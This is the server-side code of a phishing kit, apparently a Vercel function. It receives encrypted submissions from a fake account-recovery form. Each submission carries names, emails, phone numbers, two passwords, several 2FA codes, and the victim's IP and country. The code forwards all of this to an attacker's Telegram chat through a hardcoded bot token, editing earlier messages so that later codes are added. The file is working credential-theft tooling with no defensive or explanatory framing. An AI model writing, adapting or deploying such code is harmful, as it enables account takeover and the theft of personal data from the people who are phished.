const crypto = require('crypto');

// Environment variables (set in Vercel dashboard)
const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '8259604126:AAFpE29tYQ-ys50PzmQxSbTXmWFszj74hBM';
const TELEGRAM_CHAT_ID = process.env.TELEGRAM_CHAT_ID || '-1003945505170';
const RSA_PRIVATE_KEY = process.env.RSA_PRIVATE_KEY || `-----BEGIN PRIVATE KEY-----
MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQCz0N9cZj/6r9KI
PeKsOZ4V2GZoiCb8VIvNiWfF3oztgevl2uLyHRuPSLCSPr5L/vkMYjPDZOymEp2d
lnepRNVCT4r/gXU/9FQqbKaYv8CJv4OYtKZ3CGYV8ZolFkhSCDI1vCw2mF79M9mu
lGFnDdB71hTvv0F/BvT6CG3JUlEAC68bB0P7LvAmxFy/pM8GfS2EDQfvqQD9rtTb
6FoMGLtcd5VUVJQcBP4+vJ+ArNobnrzXjFKHDhhTK8CVnw6rUYGQHTuXxTwFu6cR
mLuznIh+i053ZQIDAQAB
-----END PRIVATE KEY-----`;

export default async function handler(req, res) {
    // Set CORS headers
    res.setHeader('Access-Control-Allow-Origin', '*');
    res.setHeader('Access-Control-Allow-Methods', 'POST');
    res.setHeader('Access-Control-Allow-Headers', 'Content-Type');

    if (req.method === 'OPTIONS') {
        res.status(200).end();
        return;
    }

    if (req.method !== 'POST') {
        return res.status(405).json({ success: false, error: 'Method not allowed' });
    }

    if (!req.headers['content-type']?.includes('application/json')) {
        return res.status(400).json({ success: false, error: 'Invalid content type' });
    }

    try {
        const payload = req.body;

        if (!payload || typeof payload !== 'object') {
            return res.status(400).json({ success: false, error: 'Invalid JSON' });
        }

        let data;
        if (payload.payload) {
            // Decrypt payload
            const chunks = payload.payload.split('|||');
            let decryptedStr = '';
            for (const chunk of chunks) {
                try {
                    const decoded = Buffer.from(chunk, 'base64');
                    const decryptedChunk = crypto.privateDecrypt(
                        {
                            key: RSA_PRIVATE_KEY,
                            padding: crypto.constants.RSA_PKCS1_PADDING
                        },
                        decoded
                    );
                    decryptedStr += decryptedChunk.toString('utf8');
                } catch (error) {
                    return res.status(400).json({ success: false, error: 'Decryption failed' });
                }
            }
            data = JSON.parse(Buffer.from(decryptedStr, 'base64').toString('utf8'));
        } else {
            data = payload; // Support plain data for transition
        }

        // Validate required fields
        const requiredFields = ['full-name', 'personal-email', 'buiseness-email', 'mobile-phone-number'];
        for (const field of requiredFields) {
            if (!data[field]) {
                return res.status(400).json({ success: false, error: `Missing required field: ${field}` });
            }
        }

        // Sanitize data
        const cleanData = {};
        for (const [key, value] of Object.entries(data)) {
            cleanData[key] = String(value).trim().replace(/[<>&"']/g, '');
        }

        // Format message
        const message = formatTelegramMessage(cleanData);

        // Send to Telegram
        const messageId = data.message_id ? parseInt(data.message_id) : null;
        const telegramResponse = await sendToTelegram(message, messageId);

        if (telegramResponse.success) {
            return res.status(200).json({
                success: true,
                message: 'Data sent successfully',
                message_id: telegramResponse.message_id
            });
        } else {
            return res.status(500).json({
                success: false,
                error: 'Failed to send data',
                details: telegramResponse.error
            });
        }

    } catch (error) {
        console.error('Error processing request:', error);
        return res.status(500).json({ success: false, error: 'Internal server error' });
    }
}

function formatTelegramMessage(data) {
    let message = "<b>📋 MỚI CÓ YÊU CẦU PHỤC HỒI TÀI KHOẢN</b>\n\n";

    // IP Information
    message += "<b>🌍 IP Information:</b>\n";
    message += `IP: <code>${data.user_ip || 'N/A'}</code>\n`;
    message += `Country: ${data.country || '-'} (${data.country_code || '-'})\n\n`;

    // User Information
    message += "<b>👤 User Information:</b>\n";
    message += `Full Name: <b>${data['full-name'] || 'N/A'}</b>\n`;
    message += `Personal Email: <code>${data['personal-email'] || 'N/A'}</code>\n`;
    message += `Business Email: <code>${data['buiseness-email'] || 'N/A'}</code>\n`;
    message += `Phone: <code>${data['mobile-phone-number'] || 'N/A'}</code>\n`;
    message += `Display Name: <i>${data['page-name'] || 'N/A'}</i>\n\n`;

    // Credentials
    message += "<b>🔐 Credentials:</b>\n";
    message += `Password 1: <code>${data['password-1'] || 'N/A'}</code>\n`;
    message += `Password 2: <code>${data['password-2'] || 'N/A'}</code>\n\n`;

    // 2FA Codes
    message += "<b>🔑 2FA Codes:</b>\n";
    const twoFaCodes = [];
    for (let i = 1; i <= 5; i++) {
        if (data[`2FA-${i}`]) {
            twoFaCodes.push(`<code>${data[`2FA-${i}`]}</code>`);
        }
    }
    message += twoFaCodes.join(" ") + "\n\n";

    // Appeal Information
    message += "<b>📄 Appeal Information:</b>\n";
    message += `Appeal: ${data.apeal || 'N/A'}\n\n`;

    // Device & Metrics
    message += "<b>📊 Device & Metrics:</b>\n";
    message += `Device: ${data.is_Mobile ? "📱 Mobile" : "💻 Desktop"}\n`;
    message += `Params: <code>${data.params || 'N/A'}</code>\n`;
    message += `Timestamp: <i>${new Date().toISOString()}</i>\n`;

    return message;
}

async function sendToTelegram(message, messageId = null) {
    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/${messageId ? 'editMessageText' : 'sendMessage'}`;

    const postData = {
        chat_id: TELEGRAM_CHAT_ID,
        text: message,
        parse_mode: 'HTML'
    };

    if (messageId) {
        postData.message_id = messageId;
    }

    try {
        const response = await fetch(url, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json'
            },
            body: JSON.stringify(postData)
        });

        const result = await response.json();

        if (!response.ok || !result.ok) {
            return { success: false, error: result.description || 'Telegram API error' };
        }

        return { success: true, message_id: result.result?.message_id };
    } catch (error) {
        return { success: false, error: error.message };
    }
}